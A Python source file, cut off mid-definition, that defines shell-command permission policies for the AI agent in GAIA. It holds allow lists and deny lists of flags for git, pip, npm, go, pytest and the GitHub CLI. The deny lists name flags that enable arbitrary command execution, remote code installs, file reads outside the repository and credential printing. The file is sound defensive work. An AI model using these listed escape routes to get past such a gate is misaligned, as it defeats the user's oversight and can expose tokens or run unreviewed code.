_GIT_READ_DENIED_FLAGS = frozenset(
    {
        "--ext-diff",
        "--textconv",
        "--filters",
        "--output",
        "-O",
        "--open-files-in-pager",
        "--no-index",
        "--upload-pack",
        "--receive-pack",
        "--exec",
    }
)

_GIT_READ_DENIED_FLAG_REASONS = {
    "--ext-diff": "it runs the program named by the repository's own "
    "diff.external setting — arbitrary command execution wearing a diff's "
    "clothes. Read the diff as git prints it",
    "--textconv": "it runs the program named by the repository's own textconv "
    "filter, which is arbitrary command execution",
    "--output": "it writes git's output to a file instead of returning it, "
    "which this grant does not cover. Read the output from stdout",
    "-O": "it launches the program you name as a pager, which is arbitrary "
    "command execution",
    "--open-files-in-pager": "it launches the program you name as a pager, "
    "which is arbitrary command execution",
    "--filters": "it runs the repository's configured smudge/clean filter, "
    "which is arbitrary command execution",
    "--no-index": "it compares two paths anywhere on the filesystem rather "
    "than anything in this repository, which turns a diff into a file read",
    "--upload-pack": "it names the program git runs on the other end of a "
    "transfer, which is arbitrary command execution",
    "--receive-pack": "it names the program git runs on the other end of a "
    "transfer, which is arbitrary command execution",
    "--exec": "it names the program git runs on the other end of a transfer, "
    "which is arbitrary command execution",
}

#: `git branch` is a read here. These turn it into a write, and one of them
#: (`-D`) throws away commits that exist nowhere else.
_GIT_BRANCH_DENIED_FLAGS = frozenset(
    {
        "-d",
        "-D",
        "--delete",
        "-m",
        "-M",
        "--move",
        "-c",
        "-C",
        "--copy",
        "-f",
        "--force",
        "-u",
        "--set-upstream",
        "--set-upstream-to",
        "--unset-upstream",
        "--edit-description",
    }
)


#: Short options of git's diff machinery that need a value (``-SOAuth``,
#: ``-S OAuth``), and those whose value is optional and attached only (``-M50%``).
#: Either way git reads the rest of a short cluster as the value.
_GIT_DIFF_VALUE_SHORT = frozenset({"-S", "-G", "-l", "-I"})
_GIT_DIFF_OPTIONAL_VALUE_SHORT = frozenset({"-U", "-M", "-C", "-B", "-X"})
_GIT_LOG_VALUE_SHORT = _GIT_DIFF_VALUE_SHORT | {"-n", "-L"}

#: Only the subcommands that define ``--text`` (diff, log, show, grep, stash) exempt
#: it; on blame or cat-file git reads it as ``--textconv``. ``--filter`` is
#: exempt on log alone: git releases older than ``cat-file --filter`` read it
#: there as ``--filters``.
_GIT_TEXT = frozenset({"--text"})

#: `git checkout` takes one operand, the branch to switch to. Anything shaped
#: like a path is a restore, not a switch: git overwrites the file from the
#: index or the named branch, and the uncommitted change is gone. A branch
#: name cannot start with `.` or `/`, cannot contain `:` (and `:/` is
#: pathspec magic, `:/text` a revision search), and cannot contain the glob
#: markers `*`, `?`, or `[` anywhere, so those shapes are paths by
#: elimination. The one form this cannot tell from a branch is a bare
#: relative path (`git checkout src/foo.py`), which stays approval-gated and
#: is covered by the coding skill guidance instead.
_GIT_CHECKOUT_PATH_REASON = (
    "it names a path to restore, not a branch to switch to: checkout "
    "overwrites that file from the index, discarding uncommitted changes. "
    "Switch branches by naming the branch alone, or let the user restore "
    "the file"
)
_GIT_CHECKOUT_PATH_PREFIXES = {
    ".": _GIT_CHECKOUT_PATH_REASON,
    "/": _GIT_CHECKOUT_PATH_REASON,
    ":": _GIT_CHECKOUT_PATH_REASON,
}
_GIT_CHECKOUT_PATH_SUBSTRINGS = {
    "*": _GIT_CHECKOUT_PATH_REASON,
    "?": _GIT_CHECKOUT_PATH_REASON,
    "[": _GIT_CHECKOUT_PATH_REASON,
}


def _git_read(
    *,
    denied_flags: frozenset[str] = frozenset(),
    denied_flag_reasons: Mapping[str, str] | None = None,
    denied_actions: frozenset[str] = frozenset(),
    no_operands: bool = False,
    value_flags: frozenset[str] = frozenset(),
    optional_value_flags: frozenset[str] = frozenset(),
    exact_options: frozenset[str] = frozenset(),
) -> Subcommand:
    """One read-only git subcommand — free-form, because its operands are
    revisions and pathspecs rather than an action word.

    git keeps a flag DENYLIST where go, npm, pip and uv get an allowlist, and
    that is a decision rather than an omission. git's dangerous options are
    almost all LEADING ones, which the action-first rule refuses outright
    before a subcommand is even read; what is left is the short, stable list
    above. Its read flags, meanwhile, number in the hundreds and are
    overwhelmingly inert, so an allowlist would refuse ordinary reads far more
    often than it caught anything — and a gate that blocks
    ``git log --format=...`` is a gate people switch off.
    """
    return Subcommand(
        free_form=True,
        no_operands=no_operands,
        value_flags=value_flags,
        optional_value_flags=optional_value_flags,
        exact_options=exact_options,
        denied_actions=denied_actions,
        denied_flags=_GIT_READ_DENIED_FLAGS | denied_flags,
        denied_flag_reasons={
            **_GIT_READ_DENIED_FLAG_REASONS,
            **(denied_flag_reasons or {}),
        },
    )


def _git_write(
    reason: str,
    *,
    denied_flags: frozenset[str] = frozenset(),
    denied_flag_reasons: Mapping[str, str] | None = None,
    value_flags: frozenset[str] = frozenset(),
    denied_operand_prefixes: Mapping[str, str] | None = None,
    denied_operand_substrings: Mapping[str, str] | None = None,
    max_operands: int | None = None,
    operands_require_flags: frozenset[str] = frozenset(),
    operands_refuse_flags: frozenset[str] = frozenset(),
) -> Subcommand:
    """One confirmable git write. *reason* is the line the user approves, so it
    says what this subcommand does — ``git add`` and ``git checkout`` are both
    writes and are not the same risk."""
    return Subcommand(
        free_form=True,
        confirm=True,
        confirm_reason=reason,
        value_flags=value_flags,
        denied_flags=_GIT_READ_DENIED_FLAGS | denied_flags,
        denied_flag_reasons={
            **_GIT_READ_DENIED_FLAG_REASONS,
            **(denied_flag_reasons or {}),
        },
        denied_operand_prefixes=denied_operand_prefixes or {},
        denied_operand_substrings=denied_operand_substrings or {},
        max_operands=max_operands,
        operands_require_flags=operands_require_flags,
        operands_refuse_flags=operands_refuse_flags,
    )


_INTERACTIVE_HANG = (
    "it waits for input on a stdin that is closed for an agent, so the command "
    "never returns. Pass what it needs on the command line instead"
)

# ---------------------------------------------------------------------------
# python, and the CLIs a build/test loop reaches for
# ---------------------------------------------------------------------------
#
# `python <script.py>` is ALLOW, and that is the widest single decision in this
# file. The loaded skill grant pre-authorizes execution of project scripts;
# the separate `execute_python_file` tool still requires per-call confirmation.
# A project script can perform arbitrary actions, including actions refused by
# the CLI tables. This grant is consent to execution, not a sandbox.
#
# `python -c` is refused because the grant requires a reviewable file in the
# checkout. It does not make file execution safer or prevent a trusted script
# from launching other programs. Interactive mode and stdin programs are also
# outside the grant's invocation contract.

#: Every ``-m`` target must itself be policed, so ``-m`` cannot be the way
#: around a policy: ``python -m pytest --pdb`` is refused because
#: ``pytest --pdb`` is. ``pip`` is deliberately NOT here — it reaches the
#: network and installs code, a capability beyond "run this checkout's code",
#: so it needs its own ``shell:execute:pip`` grant rather than riding python's.
_PYTHON_MODULES = frozenset({"pytest", "black", "isort", "ruff"})

#: Operand shapes that turn an install into fetch-and-run of code nobody named.
#: A package NAME is a write one line of prompt can describe; a URL is not.
_REMOTE_OPERAND_REASON = (
    "it installs code fetched from a location named on the command line rather "
    "than a package named in the project's own manifest — a prompt cannot "
    "vouch for what is at that address. Add the dependency to the project's "
    "requirements/pyproject and install from there"
)

_STDIN_OPERAND_REASON = (
    "a bare '-' reads the program from stdin, which is the same "
    "arbitrary-code path as -c: nothing in the checkout was reviewed and "
    "nothing in this table can gate it"
)

_REMOTE_OPERAND_PREFIXES = {
    prefix: _REMOTE_OPERAND_REASON
    for prefix in (
        "http://",
        "https://",
        "ftp://",
        "git+",
        "hg+",
        "svn+",
        "bzr+",
        "file:",
    )
}

#: Flags that repoint a Python installer at a different index or install root.
#: A private index is a supply-chain substitution the package name never shows.
_PIP_DENIED_FLAGS = frozenset(
    {
        "-i",
        "--index-url",
        "--extra-index-url",
        "--find-links",
        "--trusted-host",
        "--target",
        "-t",
        "--prefix",
        "--root",
        "--proxy",
    }
)

_PIP_DENIED_FLAG_REASONS = {
    flag: "it points the installer at an index, mirror, or install root chosen "
    "on the command line, which substitutes what a package name means"
    for flag in _PIP_DENIED_FLAGS
}

_PIP_INSTALL_VALUE_FLAGS = frozenset(
    {"-r", "--requirement", "-e", "--editable", "-c", "--constraint"}
)

#: pip's flags are an ALLOWLIST: `--global-option`, `--install-option` and
#: `--config-settings` all hand arguments to the package's own build script, so
#: the denylist would have to stay ahead of pip's build-backend surface
#: forever. Anything absent is refused.
_PIP_COMMON_FLAGS = frozenset(
    {
        "-q",
        "--quiet",
        "-v",
        "--verbose",
        "--no-input",
        "--disable-pip-version-check",
        "--no-cache-dir",
    }
)

#: `pip list` / `show` / `freeze` / `check`. Kept SEPARATE from the install set
#: on purpose: `-f` here is `pip show --files`, and `-f` on an install is
#: `--find-links`, which is on the denylist. One shared allowlist would have
#: let the install inherit the read's spelling of a denied flag.
_PIP_READ_FLAGS = _PIP_COMMON_FLAGS | frozenset(
    {
        "--local",
        "-l",
        "--not-required",
        "--outdated",
        "--uptodate",
        "--editable-only",
        "--all",
        "--files",
        "-f",
        "--user",
    }
)

_PIP_INSTALL_FLAGS = _PIP_COMMON_FLAGS | frozenset(
    {
        "-U",
        "--upgrade",
        "--force-reinstall",
        "--no-deps",
        "--dry-run",
        "--user",
        "--no-warn-script-location",
    }
)

_PIP_READ_VALUE_FLAGS = frozenset({"--format", "--exclude", "--python-version"})

#: `uv` is not pip. Its own vocabulary — `uv sync --frozen` is the single most
#: common uv line in CI, and none of pip's flags spell it.
_UV_ALLOWED_FLAGS = _PIP_COMMON_FLAGS | frozenset(
    {
        "--frozen",
        "--locked",
        "--offline",
        "--no-dev",
        "--dev",
        "--all-extras",
        "--all-packages",
        "--all-groups",
        "--no-install-project",
        "--inexact",
        "--upgrade",
        "-U",
        "--no-sync",
        "--seed",
        "--clear",
        "--system",
        "--no-progress",
        "--outdated",
    }
)

_UV_VALUE_FLAGS = frozenset(
    {
        "--extra",
        "--group",
        "--no-group",
        "--only-group",
        "--package",
        "--python",
        "-p",
        "--depth",
        "--resolution",
        "--prerelease",
        "--upgrade-package",
        "--format",
        "--prompt",
    }
)

#: npm's own escape hatches: a different registry, a different install root, a
#: different shell to run scripts in, or a config file that sets all three.
_NPM_DENIED_FLAGS = frozenset(
    {
        "--prefix",
        "-C",
        "--registry",
        "--script-shell",
        "--userconfig",
        "--globalconfig",
        "--node-options",
        "-g",
        "--global",
    }
)

_NPM_DENIED_FLAG_REASONS = {
    "--prefix": "it installs outside this project, where nothing here can see it",
    "-C": "it runs npm against a different directory than the one that was checked",
    "--registry": "it fetches packages from a server named on the command "
    "line, which substitutes what every package name in the lockfile means",
    "--script-shell": "it picks the shell that package scripts run in, which "
    "is arbitrary command execution",
    "--userconfig": "it loads an npm config chosen on the command line, which "
    "can set the registry and the script shell together",
    "--globalconfig": "it loads an npm config chosen on the command line, "
    "which can set the registry and the script shell together",
    "--node-options": "it injects options into the node process that runs the "
    "scripts, including ones that preload arbitrary modules",
    "-g": "it installs into the machine rather than this project",
    "--global": "it installs into the machine rather than this project",
}


#: npm's flags are an ALLOWLIST because npm accepts ANY of its config keys as
#: a command-line flag — `--script-shell`, `--registry` and every future one
#: included. A denylist over an open-ended namespace is not a list, it is a
#: guess. These are the ones a build/test loop actually uses.
_NPM_ALLOWED_FLAGS = frozenset(
    {
        "--silent",
        "-s",
        "--json",
        "--long",
        "--parseable",
        "-p",
        "--all",
        "-a",
        "--no-audit",
        "--no-fund",
        "--no-progress",
        "--no-color",
        "--dry-run",
        "--if-present",
        "--ignore-scripts",
        "--legacy-peer-deps",
        "--no-save",
        "--save",
        "--save-dev",
        "--save-exact",
        "--save-optional",
        "--save-peer",
        "--package-lock-only",
        "--workspaces",
        "--include-workspace-root",
    }
)

#: Value-taking npm flags whose value is data.
_NPM_VALUE_FLAGS = frozenset(
    {
        "--depth",
        "--loglevel",
        "--omit",
        "--include",
        "--workspace",
        "-w",
        "--prefer-offline",
    }
)

#: The same flags on a rule that refuses every operand (`npm ci --omit=dev`).
#: Attached-only: spaced, `--omit dev` and `--omit left-pad` parse identically
#: here, and the second must stay refused.
_NPM_INLINE_VALUE_FLAGS = _NPM_VALUE_FLAGS


def _npm_read() -> Subcommand:
    """One read-only npm subcommand."""
    return Subcommand(
        free_form=True,
        strict_flags=True,
        allowed_flags=_NPM_ALLOWED_FLAGS,
        value_flags=_NPM_VALUE_FLAGS,
        denied_flags=_NPM_DENIED_FLAGS,
        denied_flag_reasons=_NPM_DENIED_FLAG_REASONS,
    )


def _npm_manifest_write(reason: str) -> Subcommand:
    """An npm write that acts only on what the project already declares.

    Deliberately has neither actions nor value-taking flags: the sole thing
    separating ``npm install`` (this project's lockfile — confirmable) from
    ``npm install left-pad`` (fetch and run someone else's code — refused) is
    that the package name is read as an operand and refused there.
    """
    return Subcommand(
        confirm=True,
        confirm_reason=reason,
        strict_flags=True,
        allowed_flags=_NPM_ALLOWED_FLAGS,
        inline_value_flags=_NPM_INLINE_VALUE_FLAGS,
        denied_flags=_NPM_DENIED_FLAGS,
        denied_flag_reasons=_NPM_DENIED_FLAG_REASONS,
    )


def _npm_run() -> Subcommand:
    """``npm run <script>`` — free-form because the script name is data."""
    return Subcommand(
        free_form=True,
        confirm=True,
        confirm_reason="runs a script defined in this project's package.json — "
        "whatever that script says to do",
        strict_flags=True,
        allowed_flags=_NPM_ALLOWED_FLAGS,
        value_flags=_NPM_VALUE_FLAGS,
        denied_flags=_NPM_DENIED_FLAGS,
        denied_flag_reasons=_NPM_DENIED_FLAG_REASONS,
    )


#: Go's build flags that hand a step to a program named on the command line.
#: ``go test -exec ./anything`` is the whole shell in one flag.
_GO_DENIED_FLAGS = frozenset(
    {
        "-exec",
        "-toolexec",
        "-overlay",
        "-ldflags",
        "-gcflags",
        "-asmflags",
        "-pkgdir",
        "-modfile",
        "-o",
        # `go vet -vettool=./x` runs ./x. Listed explicitly even though
        # strict_flags already refuses the unknown, so the reason survives.
        "-vettool",
        "-gccgoflags",
        "-gccgo",
        "-compiler",
    }
)

_GO_DENIED_FLAG_REASONS = {
    "-exec": "it runs the compiled binary through a program you name, which "
    "is arbitrary command execution",
    "-toolexec": "it runs every compiler and linker invocation through a "
    "program you name, which is arbitrary command execution",
    "-overlay": "it replaces source files with ones listed in a JSON file, so "
    "what compiles is not what is in the checkout",
    "-ldflags": "it passes flags straight to the linker and the host C "
    "toolchain, which can load a compiler plugin",
    "-gcflags": "it passes flags straight to the compiler and the host C "
    "toolchain, which can load a compiler plugin",
    "-asmflags": "it passes flags straight to the assembler and the host C "
    "toolchain, which can load a compiler plugin",
    "-pkgdir": "it reads and writes compiled packages outside the checkout",
    "-modfile": "it builds against a module file chosen on the command line "
    "rather than the project's own go.mod",
    "-o": "it writes the built binary to a path chosen on the command line; "
    "this grant builds and tests, it does not place artefacts",
    "-vettool": "it runs the analysis tool you name instead of go's own, "
    "which is arbitrary command execution",
    "-gccgoflags": "it passes flags straight to gccgo and the host C "
    "toolchain, which can load a compiler plugin",
    "-gccgo": "it names the compiler binary to build with, which is arbitrary "
    "command execution",
    "-compiler": "it selects the compiler binary to build with, which is "
    "arbitrary command execution",
}

#: go flags that name a file to WRITE. Allowed, but only inside the checkout —
#: `-coverprofile=cover.out` is an ordinary CI line and
#: `-coverprofile=/etc/crontab` is a file-truncate primitive, and the only
#: thing separating them is the value.
_GO_PATH_VALUE_FLAGS = frozenset(
    {
        "-coverprofile",
        "-cpuprofile",
        "-memprofile",
        "-blockprofile",
        "-mutexprofile",
        "-outputdir",
    }
)

#: `go help build`, `go help test` and `go help vet`, audited flag by flag: the
#: ones that name neither a program, nor a toolchain, nor a path outside the
#: module. Anything absent is refused rather than passed through — see
#: Subcommand.strict_flags for why go gets the allowlist and git does not.
_GO_ALLOWED_FLAGS = frozenset(
    {
        "-v",
        "-x",
        "-n",
        "-a",
        "-work",
        "-race",
        "-msan",
        "-asan",
        "-cover",
        "-short",
        "-json",
        "-failfast",
        "-benchmem",
        "-trimpath",
        "-e",
        "-deps",
        "-u",
        "-m",
        "-versions",
        "-find",
        "-test",
        "-linkshared",
        "-fullpath",
        "-c",
        "-i",
        "-all",
        "-src",
    }
)

#: Value-taking go flags whose value is data — a count, a duration, a regexp, a
#: build-tag list — never a program and never a path outside the module.
_GO_VALUE_FLAGS = frozenset(
    {
        "-run",
        "-bench",
        "-benchtime",
        "-count",
        "-timeout",
        "-parallel",
        "-cpu",
        "-tags",
        "-mod",
        "-buildmode",
        "-buildvcs",
        "-shuffle",
        "-covermode",
        "-coverpkg",
        "-list",
        "-f",
        "-p",
        "-lang",
        "-fuzz",
        "-fuzztime",
        "-skip",
    }
)


def _go_run(
    *,
    denied_flags: frozenset[str] = frozenset(),
    denied_flag_reasons: Mapping[str, str] | None = None,
) -> Subcommand:
    """One go subcommand that compiles or inspects the packages in the checkout.

    ALLOW, on the same reasoning as ``pytest``: it builds and runs the
    project's own code. What it must not do is hand a step to a program named
    on the command line, which is what ``_GO_DENIED_FLAGS`` is for.
    """
    return Subcommand(
        free_form=True,
        strict_flags=True,
        allowed_flags=_GO_ALLOWED_FLAGS,
        value_flags=_GO_VALUE_FLAGS,
        path_value_flags=_GO_PATH_VALUE_FLAGS,
        denied_flags=_GO_DENIED_FLAGS | denied_flags,
        denied_flag_reasons={**_GO_DENIED_FLAG_REASONS, **(denied_flag_reasons or {})},
    )


def _formatter(
    binary: str,
    what: str,
    *,
    allowed_flags: frozenset[str],
    value_flags: frozenset[str],
    denied_flags: frozenset[str],
) -> BinaryPolicy:
    """A source formatter/linter — ALLOW, including when it rewrites files.

    It is strictly weaker than the ``python <script.py>`` grant next to it: a
    formatter edits files in the checkout to a fixed shape, where a script can
    do anything at all. Gating the weaker one while the stronger runs unasked
    would buy nothing and cost a prompt on every ``--fix``.

    What is still refused is the config flag: pointing the tool at settings
    outside the checkout changes what "formatted" means, and for ``ruff`` it
    also chooses which rules run.
    """
    return BinaryPolicy(
        binary=binary,
        summary=(
            f"{binary} — {what}. Checks and rewrites source files inside this "
            "checkout; refuses a config file or paths from outside it."
        ),
        install_hint=(
            f"Install {binary} with 'uv pip install -e \".[dev]\"' (or 'pip "
            f"install {binary}'). Verify with '{binary} --version'."
        ),
        positional=Subcommand(
            path_operands=True,
            allowed_flags=allowed_flags
            | frozenset({"-q", "--quiet", "-v", "--verbose"}),
            value_flags=value_flags,
            denied_flags=denied_flags,
            denied_flag_reasons={
                flag: (
                    "it takes settings or source from outside this checkout, "
                    "which changes what the tool actually does to the files"
                )
                for flag in denied_flags
            },
            denied_operand_prefixes={"-": _STDIN_OPERAND_REASON},
        ),
    )


BINARY_POLICIES: dict[str, BinaryPolicy] = {
    # GAIA's own CLI, for the automations skill only: its automations and the
    # Discord bridge's GitHub watches. Nothing else of `gaia` is reachable from
    # a skill — no setup, no config, no connectors — and `gaia skill` is never
    # offered at all (HUMAN_ONLY_GAIA_SUBCOMMANDS).
    "gaia": BinaryPolicy(
        binary="gaia",
        confirm_summary="changes what GAIA does on its own and reports to you",
        summary=(
            "GAIA's own CLI — lists and changes its reminders, alerts, triggers "
            "and summaries, and the Discord bridge's GitHub watches; every "
            "change asks first."
        ),
        install_hint=(
            "The `gaia` command ships with GAIA. Reinstall GAIA from "
            "https://amd-gaia.ai/docs/guides/install to restore it."
        ),
        subcommands={
            "automation": Subcommand(
                actions=frozenset({"list", "ci-status"}),
                confirm_actions=frozenset(
                    {"add", "edit", "pause", "resume", "run", "remove"}
                ),
                value_flags=frozenset(
                    {
                        "--name",
                        "--prompt",
                        "--say",
                        "--at",
                        "--every",
                        "--check",
                        "--quiet",
                        "--days",
                        "--rename",
                        "--repo",
                        "--branch",
                    }
                ),
                allowed_flags=frozenset({"--alert", "--all", "--plain"}),
                strict_flags=True,
            ),
            "discord": Subcommand(
                actions=frozenset({"watches", "always-allowed"}),
                confirm_actions=frozenset({"watch", "unwatch"}),
                value_flags=frozenset({"--repo", "--mine"}),
                allowed_flags=frozenset(),
                strict_flags=True,
            ),
        },
    ),
    "gh": BinaryPolicy(
        binary="gh",
        refuse_bundled_short_flags=True,
        github_only=True,
        confirm_summary="writes to GitHub",
        # Issue numbers and repo slugs, not paths — nothing for the shell
        # tool's path scan to check.
        remote_operands=True,
        summary=(
            "GitHub CLI — reads issues, pull requests, releases, and runs; "
            "comments, pull requests, and labels only with your per-command "
            "approval."
        ),
        install_hint=(
            "Install the GitHub CLI from https://cli.github.com (winget install "
            "GitHub.cli / brew install gh / apt install gh), then authenticate "
            "with 'gh auth login'. Verify with 'gh auth status'."
        ),
        subcommands={
            # `close` is never offered: the triage skill's own rule is "never
            # close an issue on your own judgement", and closing is the one
            # issue write that silently ends someone else's thread.
            "issue": _gh(
                {"list", "view", "status"},
                {"create", "comment", "edit"},
                never_offered={"close": _GH_CLOSES_ISSUE},
            ),
            # `create` and `comment`. `merge` lands code and `close` kills a
            # contribution — neither is triage, and both are irreversible in
            # ways a one-line prompt understates, so neither is offered.
            # `create` is neither: it opens a proposal on a branch that already
            # exists, and the alternative is an agent that does the work and
            # then cannot hand it over.
            "pr": _gh(
                {"list", "view", "diff", "checks", "status"},
                {"create", "comment"},
                never_offered={"merge": _GH_MERGES_PR, "close": _GH_CLOSES_PR},
            ),
            "repo": _gh({"list", "view"}),
            "release": _gh({"list", "view"}),
            "run": _gh({"list", "view"}),
            # `delete` is absent: deleting a label strips it from every issue
            # that carries it, which no per-call prompt makes visible.
            "label": _gh({"list"}, {"create", "edit"}),
            "search": _gh({"issues", "prs", "repos", "code", "commits"}),
            # `status` only. `gh auth token` prints the credential — and so
            # does `gh auth status -t`, which is why auth carries its own
            # denylist instead of the shared read one.
            "auth": _gh(
                {"status"},
                denied_flags=_GH_AUTH_DENIED_FLAGS,
                denied_flag_reasons=_GH_AUTH_DENIED_FLAG_REASONS,
                # `-a` is --active here, not --assignee: read as taking a value,
                # `-at` hides --show-token behind it.
                value_flags=_GH_AUTH_VALUE_FLAGS,
            ),
            "api": _GH_API,
        },
        setup=BinarySetup(
            install_commands={
                # Non-interactive flags are required, not tidiness: an agent's
                # child has no terminal, so winget's agreement prompts would
                # block forever rather than ask anyone.
                "win32": (
                    "winget",
                    "install",
                    "--id",
                    "GitHub.cli",
                    "--exact",
                    "--source",
                    "winget",
                    "--accept-package-agreements",
                    "--accept-source-agreements",
                ),
                "darwin": ("brew", "install", "gh"),
                # Linux is deliberately absent. gh is not in the default Debian
                # or Fedora repositories, so `apt install gh` installs nothing
                # on a stock box, and the real path adds GitHub's apt/dnf repo
                # — a root-level trust change that belongs to the user, not to
                # an agent acting for them. Linux users get the URL instead.
            },
            install_docs_url="https://cli.github.com",
            # --json makes gh report state as data. The text form is prose that
            # changes between releases; parsing it is how a logged-in user gets
            # told they are logged out.
            auth_status_argv=("auth", "status", "--json", "hosts"),
            # Verified to run with stdin closed: gh prints the one-time code and
            # the device URL to stderr, then polls until the user finishes in a
            # browser. --hostname is required non-interactively, and
            # --git-protocol keeps it from asking a question nobody can answer.
            auth_login_argv=(
                "auth",
                "login",
                "--web",
                "--hostname",
                "github.com",
                "--git-protocol",
                "https",
                "--scopes",
                "repo,read:org",
            ),
            # `repo` covers reading and commenting on issues and PRs, including
            # private repositories; `read:org` is what org-scoped reads need.
            # Not `workflow`, not `gist`, not `delete_repo` — nothing the triage
            # skill's own command table can reach. gh adds its own floor on top;
            # verification checks that these are present, never that nothing
            # else is, since the floor is gh's call and not a widening by GAIA.
            required_scopes=frozenset({"repo", "read:org"}),
        ),
    ),
    # `pytest` is NOT a read-only grant in the sense `gh` is — it EXECUTES the
    # project's own test code with consent from the loaded skill. The separate
    # execute_python_file tool requires per-call confirmation. This policy
    # restricts invocation shape: no
    # plugin injection, no interactive hang, no write outside the run, no
    # pointing pytest at config/paths outside the checkout. It does not, and
    # cannot, sandbox what the tests themselves do.
    #
    # Flags are an ALLOWLIST here (unlike `gh`'s denylist): a no-subcommand
    # binary parses the caller's arguments far more directly, so an
    # unreviewed flag is refused by default rather than passed through.
    #
    # Deliberately ABSENT — refused by simply not being in `allowed_flags` /
    # `value_flags` / `flag_values` / `flag_value_prefixes`:
    #   -s / --capture=no          not needed for a pass/fail run
    #   -l / --showlocals          can leak env vars/secrets into output
    #   --import-mode, --assert    change how test code is loaded/rewritten
    #   anything plugin-shaped that isn't `-p no:...` (see denied below)
    "pytest": BinaryPolicy(
        binary="pytest",
        python_module="pytest",
        summary=(
            "pytest — runs the project's own test suite. This EXECUTES "
            "project code under the loaded skill grant, not a "
            "read; the grant restricts flags and paths, never what a test "
            "itself does."
        ),
        install_hint=(
            "Install pytest with 'pip install pytest' (already a dev "
            "dependency: 'uv pip install -e \".[dev]\"'). Verify with "
            "'pytest --version'."
        ),
        # pytest usually lives in a project's virtualenv, not on PATH, and the
        # coding skill is still the right guide without the shortcut.
        substitute=(
            "`python -m pytest` still runs wherever pytest is importable, once "
            "the user approves it. So does execute_python_file with a script "
            "that calls "
            "`import sys, pytest; sys.exit(pytest.main(['-q', 'tests/']))`."
        ),
        positional=Subcommand(
            path_operands=True,
            allowed_flags=frozenset(
                {
                    "-q",
                    "--quiet",
                    "-v",
                    "--verbose",
                    "-x",
                    "--exitfirst",
                    "--collect-only",
                    "--co",
                    "--no-header",
                }
            ),
            # Any value is fine for these — -k/-m are pytest's own restricted
            # keyword/marker matchers (no eval, cannot call anything), and
            # --maxfail is just a count.
            value_flags=frozenset({"-k", "-m", "--maxfail"}),
            flag_values={
                "--tb": frozenset({"auto", "long", "short", "line", "native", "no"}),
            },
            # `-p <plugin>` auto-imports and runs that plugin's code at
            # collection time. Only a `no:`-prefixed *disable* is safe; `-p`
            # naming a plugin to enable is refused (falls through to the
            # denied-value error below, same message shape as gh's -X GET).
            flag_value_prefixes={"-p": frozenset({"no:"})},
            denied_flags=frozenset(
                {
                    # Interactive debuggers hang a non-interactive run forever
                    # (this process's stdin is DEVNULL — see shell_tools.py).
                    "--pdb",
                    "--trace",
                    # Report writers. `path_value_flags` could confine
                    # these to the checkout, as it does for go's profiles;
                    # they stay denied because a pass/fail run needs none of
                    # them, so the containment would be carrying no weight.
                    "--junitxml",
                    "--result-log",
                    "--basetemp",
                    # Point pytest at a config/rootdir outside the checkout,
                    # changing what actually RUNS — not merely where output
                    # lands, so containing the path would not make it safe.
                    "-c",
                    "--rootdir",
                    # Re-injects arbitrary CLI options (including `-p` with a
                    # real plugin, or any flag denied above) via an ini
                    # override — the one flag-level bypass of every other
                    # rule in this table, so it is denied on its own.
                    "-o",
                    "--override-ini",
                }
            ),
            denied_flag_reasons={
                "--pdb": "it drops into an interactive debugger and hangs a non-interactive run forever",
                "--trace": "it drops into an interactive debugger and hangs a non-interactive run forever",
                "--junitxml": "it writes a report file outside this grant's read-only run",
                "--result-log": "it writes a report file outside this grant's read-only run",
                "--basetemp": "it picks pytest's temp directory outside this grant's read-only run",
                "-c": "it can point pytest at a config file outside the project, changing what actually runs",
                "--rootdir": "it can point pytest at a config file outside the project, changing what actually runs",
                "-o": "it overrides pytest ini options (e.g. addopts), which can re-inject any flag this grant denies",
                "--override-ini": "it overrides pytest ini options (e.g. addopts), which can re-inject any flag this grant denies",
            },
        ),
    ),
    "git": BinaryPolicy(
        binary="git",
        confirm_summary="changes this repository",
        refuse_note=(
            "Anything that publishes to a remote, rewrites history, or "
            "destroys uncommitted work is refused outright and cannot be "
            "approved — say what you would have run and let the user run it."
        ),
        summary=(
            "git — reads history, branches, and the working tree; stages, "
            "commits, and switches branches only with your per-command "
            "approval. Never pushes, resets, rebases, or rewrites history."
        ),
        install_hint=(
            "Install git from https://git-scm.com/downloads (winget install "
            "Git.Git / brew install git / apt install git). Verify with "
            "'git --version'."
        ),
        # `--no-pager` earns its place beside --version: it makes the call
        # MORE contained, not less, by taking the configured pager (a program)
        # out of the run entirely.
        bare_flags=frozenset({"--version", "--help", "-h", "-P", "--no-pager"}),
        abbreviated_options=True,
        # The read-only floor this binary had before it had a policy — see
        # BinaryPolicy.ungranted. Unchanged from the shell tool's old
        # SAFE_GIT_COMMANDS, so an agent with no skill loaded behaves as before.
        ungranted=frozenset(
            {
                "status",
                "log",
                "show",
                "diff",
                "branch",
                "remote",
                "ls-files",
                "ls-tree",
                "describe",
                "rev-parse",
                "help",
                "blame",
            }
        ),
        subcommands={
            "status": _git_read(),
            "log": _git_read(
                value_flags=_GIT_LOG_VALUE_SHORT,
                optional_value_flags=_GIT_DIFF_OPTIONAL_VALUE_SHORT,
                # `--filter` is rev-list's object filter, matched exactly by
                # the revision parser; log has no `--filters` to abbreviate.
                exact_options=frozenset({"--text", "--filter"}),
            ),
            "show": _git_read(
                value_flags=_GIT_LOG_VALUE_SHORT,
                optional_value_flags=_GIT_DIFF_OPTIONAL_VALUE_SHORT,
                exact_options=_GIT_TEXT,
            ),
            "diff": _git_read(
                value_flags=_GIT_DIFF_VALUE_SHORT,
                optional_value_flags=_GIT_DIFF_OPTIONAL_VALUE_SHORT,
                exact_options=_GIT_TEXT,
            ),
            "blame": _git_read(
                value_flags=frozenset({"-L", "-S"}),
                optional_value_flags=frozenset({"-C", "-M"}),
            ),
            "shortlog": _git_read(optional_value_flags=frozenset({"-w"})),
            "describe": _git_read(),
            "rev-parse": _git_read(),
            "merge-base": _git_read(),
            "ls-files": _git_read(value_flags=frozenset({"-x", "-X"})),
            "ls-tree": _git_read(),
            "cat-file": _git_read(),
            "grep": _git_read(
                value_flags=frozenset({"-e", "-f", "-A", "-B", "-C", "-m"}),
                exact_options=_GIT_TEXT,
            ),
            # Flags only: `git branch` lists, and `git branch <name>`
            # CREATES a ref, which free-form would have called the same read.
            "branch": _git_read(
                no_operands=True,
                # Selectors whose operand FILTERS the listing rather than
                # naming a ref to create — consumed here so `no_operands`
                # never sees them.
                value_flags=frozenset(
                    {
                        "--list",
                        "--contains",
                        "--no-contains",
                        "--merged",
                        "--no-merged",
                        "--points-at",
                        "--sort",
                        "--format",
                    }
                ),
                denied_flags=_GIT_BRANCH_DENIED_FLAGS,
                denied_flag_reasons={
